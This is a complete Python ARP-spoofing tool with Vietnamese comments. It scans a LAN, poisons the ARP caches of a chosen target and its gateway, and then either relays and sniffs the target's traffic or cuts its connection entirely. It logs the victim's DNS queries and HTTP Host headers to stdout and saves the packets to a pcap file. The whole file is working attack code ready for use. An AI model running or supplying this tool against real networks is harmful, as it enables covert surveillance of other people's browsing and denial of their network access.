#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import argparse
import sys
import os
import threading
import time
from ipaddress import IPv4Network
import scapy.all as scapy
import subprocess

class ARPSpoofer:
    def __init__(self, ip_range: str, cut_mode: bool = False) -> None:
        self.ip_range = ip_range
        self.cut_mode = cut_mode  # True = cut mạng (không forward), False = MITM (forward)
        self.gateway_info = {}
        self.client_info = []
        self.__CheckSudoPrivileges__()
        self.__SetIPForwarding__(enable=not cut_mode)

    def __CheckSudoPrivileges__(self):
        if 'SUDO_UID' not in os.environ:
            raise PermissionError("Please run this program with sudo.")

    def __SetIPForwarding__(self, enable: bool = True):
        """enable=True: forward gói (MITM). enable=False: không forward = cut mạng mục tiêu."""
        val = "1" if enable else "0"
        if sys.platform == "darwin":
            subprocess.run(["sysctl", "-w", f"net.inet.ip.forwarding={val}"], check=True)
        else:
            subprocess.run(["sysctl", "-w", f"net.ipv4.ip_forward={val}"], check=True)

    def __PerformARPScan__(self):
        answered_lst = scapy.arping(self.ip_range, verbose=0)[0]
        return [{"ip": res[1].psrc, "mac": res[1].hwsrc} for res in answered_lst]

    def __GetDefaultIface__(self):
        """Lấy tên interface mặc định (gateway). Hỗ trợ macOS và Linux."""
        if sys.platform == "darwin":
            r = subprocess.run(["route", "-n", "get", "default"], capture_output=True, text=True)
            for line in r.stdout.splitlines():
                line = line.strip()
                if line.startswith("interface:"):
                    return line.split(":", 1)[1].strip()
            return "en0"
        try:
            r = subprocess.run(["ip", "route", "show", "default"], capture_output=True, text=True)
            # format: default via 192.168.1.1 dev eth0 ...
            for part in r.stdout.strip().split():
                if part == "dev" and "dev" in r.stdout:
                    i = r.stdout.split().index("dev") + 1
                    return r.stdout.split()[i]
        except (IndexError, ValueError, FileNotFoundError):
            pass
        return "eth0"

    def __RetrieveGatewayInfo__(self, arp_res):
        if sys.platform == "darwin":
            # macOS: route -n format khác Linux, dùng route get default
            r = subprocess.run(["route", "-n", "get", "default"], capture_output=True, text=True)
            gw_ip = None
            iface = self.__GetDefaultIface__()
            for line in r.stdout.splitlines():
                line = line.strip()
                if line.startswith("gateway:"):
                    gw_ip = line.split(":", 1)[1].strip()
                    break
            if gw_ip:
                match = next((x for x in arp_res if x["ip"] == gw_ip), None)
                if match:
                    return [{"iface": iface, "ip": match["ip"], "mac": match["mac"]}]
            # fallback: coi thiết bị đầu tiên trong arp_res là gateway (thường sai nhưng có iface)
            default_iface = self.__GetDefaultIface__()
            return [{"iface": default_iface, "ip": arp_res[0]["ip"], "mac": arp_res[0]["mac"]}]

        result = subprocess.run(["route", "-n"], capture_output=True, text=True)
        routing_info = {}
        for line in result.stdout.splitlines():
            if line.strip():
                parts = line.split()
                if len(parts) >= 8:
                    dest = parts[0]
                    iface = parts[7] if len(parts) > 7 else None
                    if iface and iface != '*':
                        routing_info[dest] = iface

        gateways = []
        for item in arp_res:
            for dest, iface in routing_info.items():
                if dest == '0.0.0.0' or item["ip"].startswith(dest.split('.')[0]):
                    gateways.append({
                        "iface": iface,
                        "ip": item["ip"],
                        "mac": item["mac"]
                    })
                    break
        if gateways:
            return gateways
        default_iface = self.__GetDefaultIface__()
        return [{"iface": default_iface, "ip": arp_res[0]["ip"], "mac": arp_res[0]["mac"]}]

    def FilterClients(self, arp_res, gateway_res):
        gw_ip = gateway_res[0]["ip"] if gateway_res else None
        return [item for item in arp_res if item["ip"] != gw_ip]

    def SendARPSpoof(self, target_ip, target_mac, spoof_ip, iface=None):
        pkt = scapy.Ether(dst=target_mac) / scapy.ARP(
            op=2,
            pdst=target_ip,
            hwdst=target_mac,
            psrc=spoof_ip
        )
        if iface:
            scapy.sendp(pkt, iface=iface, verbose=False)
        else:
            scapy.sendp(pkt, verbose=False)

    def ContinuouslySendSpoofPackets(self, target_node):
        iface = self.gateway_info.get("iface")
        while True:
            self.SendARPSpoof(
                self.gateway_info["ip"],
                self.gateway_info["mac"],
                target_node["ip"],
                iface=iface
            )
            self.SendARPSpoof(
                target_node["ip"],
                target_node["mac"],
                self.gateway_info["ip"],
                iface=iface
            )
            time.sleep(1)

    def CapturePackets(self, interface):
        print(f"Đang capture gói tin trên interface: {interface}")
        scapy.sniff(
            iface=interface,
            store=False,
            prn=self.ProcessSniffedPacket
        )

    def ProcessSniffedPacket(self, pkt):
        # Lưu gói tin vào pcap
        scapy.wrpcap("requests.pcap", pkt, append=True)
        
        # Phát hiện DNS query (không mã hóa, rất phổ biến để biết người dùng đang vào web nào)
        if pkt.haslayer(scapy.DNSQR):
            query = pkt[scapy.DNSQR].qname.decode('utf-8', errors='ignore')
            # Loại bỏ dấu chấm ở cuối nếu có
            if query.endswith('.'):
                query = query[:-1]
            src_ip = pkt[scapy.IP].src if pkt.haslayer(scapy.IP) else "unknown"
            # In ra stdout với prefix đặc biệt để server.js có thể bắt được
            print(f"[TRAFFIC] {src_ip} -> {query}", flush=True)

        # Phát hiện HTTP Host query (cho các trang web không dùng HTTPS)
        if pkt.haslayer(scapy.Raw):
            load = pkt[scapy.Raw].load.decode('utf-8', errors='ignore')
            if "Host:" in load:
                lines = load.split('\n')
                for line in lines:
                    if "Host:" in line:
                        host = line.split(":", 1)[1].strip()
                        src_ip = pkt[scapy.IP].src if pkt.haslayer(scapy.IP) else "unknown"
                        print(f"[TRAFFIC] {src_ip} -> {host} (HTTP)", flush=True)
                        break

    def run(self, target_ip):
        arp_res = self.__PerformARPScan__()
        if not arp_res:
            print("Không tìm thấy thiết bị nào trong dải mạng.")
            sys.exit(1)

        self.gateway_info = self.__RetrieveGatewayInfo__(arp_res)[0]
        self.client_info = self.FilterClients(arp_res, [self.gateway_info])

        target = next((c for c in self.client_info if c["ip"] == target_ip), None)
        if not target:
            print(f"Không tìm thấy thiết bị mục tiêu: {target_ip}")
            sys.exit(1)

        print(f"Gateway: {self.gateway_info['ip']} ({self.gateway_info['mac']}) trên {self.gateway_info['iface']}")
        print(f"Đang spoof: {target['ip']} ({target['mac']})" + (" [CHẾ ĐỘ CUT MẠNG - mục tiêu mất kết nối]" if self.cut_mode else " [MITM - traffic đi qua máy bạn]"))

        t = threading.Thread(
            target=self.ContinuouslySendSpoofPackets,
            args=(target,),
            daemon=True
        )
        t.start()

        self.CapturePackets(self.gateway_info["iface"])

def main():
    parser = argparse.ArgumentParser(description="ARP Spoofer Tool")
    parser.add_argument("--range", required=True, help="Dải IP ví dụ: 192.168.1.0/24")
    parser.add_argument("--target", required=True, help="IP mục tiêu cần spoof")
    parser.add_argument("--interface", help="Tên interface (tùy chọn, tự detect nếu bỏ qua)")
    parser.add_argument("--cut", action="store_true", help="Cut mạng mục tiêu (không forward, mục tiêu mất kết nối)")

    args = parser.parse_args()

    try:
        ip_range = str(IPv4Network(args.range))
        spoofer = ARPSpoofer(ip_range, cut_mode=args.cut)
        spoofer.run(args.target)
    except KeyboardInterrupt:
        print("\nDừng ARP spoofing...")
    except Exception as e:
        print(f"Lỗi: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()